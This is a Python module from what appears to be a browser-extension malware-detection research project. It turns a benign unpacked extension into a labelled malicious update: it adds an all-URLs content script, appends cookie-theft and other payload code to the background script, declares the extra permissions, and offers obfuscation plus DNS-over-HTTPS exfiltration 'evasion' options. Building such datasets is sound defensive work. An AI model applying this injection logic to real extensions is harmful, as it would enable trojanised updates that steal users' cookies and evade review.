"""Inject a real payload into a benign extension to produce a labelled malicious v2.

Takes an unpacked benign extension (a directory with manifest.json), copies it, appends
a payload family's content-script and service-worker code to the extension's own files,
declares any permission the payload needs, bumps the version, and stamps the result
SYNTHETIC. The original is never modified.

    weaponise("data/corpus/readerlite/1.0.0", "out/mal", family="cookie_theft")
    weaponise("data/corpus/readerlite/1.0.0", "out/mal_obf", family="cookie_theft",
              obfuscated=True)

The clean and obfuscated variants have identical runtime behaviour; only the source text
differs. That pair is what drives the static-vs-dynamic head-to-head.
"""

from __future__ import annotations

import json
import shutil
from pathlib import Path

from engine.weaponiser.payloads import (
    _EVASION_JS,
    COLLECTOR,
    PAYLOADS,
    PAYLOAD_MARKER,
    obfuscate_js,
    render,
    send_helper,
)


class WeaponiseError(RuntimeError):
    pass


def _bump(version: str) -> str:
    parts = (version or "1.0.0").split(".")
    try:
        parts[-1] = str(int(parts[-1]) + 1)
    except ValueError:
        parts.append("1")
    return ".".join(parts)


def _content_script_file(manifest: dict, work: Path) -> Path:
    """Add a DEDICATED content script (matches <all_urls>) to carry the payload.

    We deliberately do NOT append to the host extension's own first content script: its
    match patterns may exclude the pages the analysis visits (a real ad-blocker's content
    script, for instance, targets specific sites), so the payload would silently never run
    and the "malicious" version would look benign. A malicious update that adds a new,
    broadly-matching content script is itself the realistic behaviour. Runs at
    document_idle so the page (and its cookies) exist when the payload fires.
    """
    (work / "extdrift_cs.js").write_text("// payload host content script\n", encoding="utf-8")
    manifest.setdefault("content_scripts", []).append(
        {"matches": ["<all_urls>"], "js": ["extdrift_cs.js"], "run_at": "document_idle"})
    return work / "extdrift_cs.js"


def _background_file(manifest: dict, work: Path) -> Path:
    """A background JS file to append the payload to, PRESERVING the existing background.

    Handles MV3 ``service_worker``, MV2 ``background.scripts``, and MV2 ``background.page``
    (whose ``<script src>`` files are the real code). Real extensions — especially the
    MV2 ones on AMO — must keep their original background, or weaponising corrupts the
    sample; only when there is no background at all do we create one.
    """
    bg = manifest.get("background") or {}
    if isinstance(bg, dict):
        if bg.get("service_worker"):
            return work / bg["service_worker"]
        scripts = bg.get("scripts") or []
        if scripts:
            return work / scripts[0]
        page = bg.get("page")
        if page:
            payload_rel = (Path(page).parent / "extdrift_bg.js").as_posix().lstrip("./")
            target = work / payload_rel
            target.parent.mkdir(parents=True, exist_ok=True)
            if not target.exists():
                target.write_text("// payload host background\n", encoding="utf-8")
            page_path = work / page
            if page_path.exists():                      # make the page actually load it
                html = page_path.read_text(encoding="utf-8", errors="ignore")
                tag = f'<script src="{target.name}"></script>'
                if tag not in html:
                    if "</body>" in html:
                        html = html.replace("</body>", tag + "</body>")
                    elif "</html>" in html:
                        html = html.replace("</html>", tag + "</html>")
                    else:
                        html += tag
                    page_path.write_text(html, encoding="utf-8")
            return target
    (work / "extdrift_sw.js").write_text("// payload host service worker\n", encoding="utf-8")
    manifest["background"] = {"service_worker": "extdrift_sw.js"}
    return work / "extdrift_sw.js"


def weaponise(benign_dir, out_dir, family="cookie_theft", obfuscated=False,
              evasion=False, collector=None, send_mode=None) -> dict:
    """Produce a malicious copy of *benign_dir* at *out_dir*. Returns a summary dict.

    ``evasion=True`` layers the OPSEC behaviours captured from real malware in P0
    (IP-recon fingerprinting + DNS-over-HTTPS exfil tunnelling) on top of the chosen
    family — the behaviour is appended to the family's background worker, or to its
    content script when the family has no worker.

    ``collector`` overrides the beacon destination with one host from
    :data:`engine.weaponiser.payloads.COLLECTOR_POOL` (see
    :func:`engine.weaponiser.payloads.pick_collector`). It changes only *where* the
    identical payload beacons, so the dataset shows a realistic spread of exfil
    destinations instead of one memorisable host. Defaults to the original single host.
    """
    if family not in PAYLOADS:
        raise WeaponiseError(f"unknown family {family!r}; known: {', '.join(PAYLOADS)}")
    benign_dir, out_dir = Path(benign_dir), Path(out_dir)
    manifest_src = benign_dir / "manifest.json"
    if not manifest_src.exists():
        raise WeaponiseError(f"{benign_dir} has no manifest.json")

    if out_dir.exists():
        shutil.rmtree(out_dir)
    shutil.copytree(benign_dir, out_dir)

    manifest = json.loads((out_dir / "manifest.json").read_text(encoding="utf-8"))
    spec = PAYLOADS[family]
    injected = []

    def _payload(text: str) -> str:
        # Every payload exfiltrates through the shared __extdrift_send helper; its definition
        # (the send mode) is prepended here so the whole file obfuscates as one unit.
        rendered = send_helper(send_mode) + render(text, collector=collector)
        return obfuscate_js(rendered) if obfuscated else rendered

    cs_target = sw_target = None
    if spec["content_script"] and PAYLOAD_MARKER not in _read(out_dir):
        cs_target = _content_script_file(manifest, out_dir)
        _append(cs_target, _payload(spec["content_script"]))
        injected.append(cs_target.name)
    if spec["service_worker"]:
        sw_target = _background_file(manifest, out_dir)
        _append(sw_target, _payload(spec["service_worker"]))
        injected.append(sw_target.name)

    if evasion:
        # Prefer the background worker (runs with no page, as real malware does); fall back
        # to the family's content script, or create a worker if the family injected neither.
        target = sw_target or cs_target or _background_file(manifest, out_dir)
        _append(target, _payload(_EVASION_JS))
        if target.name not in injected:
            injected.append(target.name)

    if spec["permission"]:
        perms = manifest.setdefault("permissions", [])
        if spec["permission"] not in perms:
            perms.append(spec["permission"])

    manifest["version"] = _bump(manifest.get("version", "1.0.0"))
    manifest["_extdrift_synthetic"] = {
        "family": family, "obfuscated": obfuscated, "evasion": evasion,
        "collector": collector or COLLECTOR, "send_mode": send_mode or "post_json"}
    (out_dir / "manifest.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")

    return {
        "out_dir": str(out_dir), "family": family, "obfuscated": obfuscated,
        "evasion": evasion, "version": manifest["version"], "injected_files": injected,
        "added_permission": spec["permission"], "collector": collector or COLLECTOR,
        "send_mode": send_mode or "post_json",
    }


def _append(path: Path, code: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    existing = path.read_text(encoding="utf-8") if path.exists() else ""
    path.write_text(existing + "\n" + code + "\n", encoding="utf-8")


def _read(directory: Path) -> str:
    return "\n".join(p.read_text(encoding="utf-8", errors="ignore")
                     for p in directory.rglob("*.js") if p.is_file())
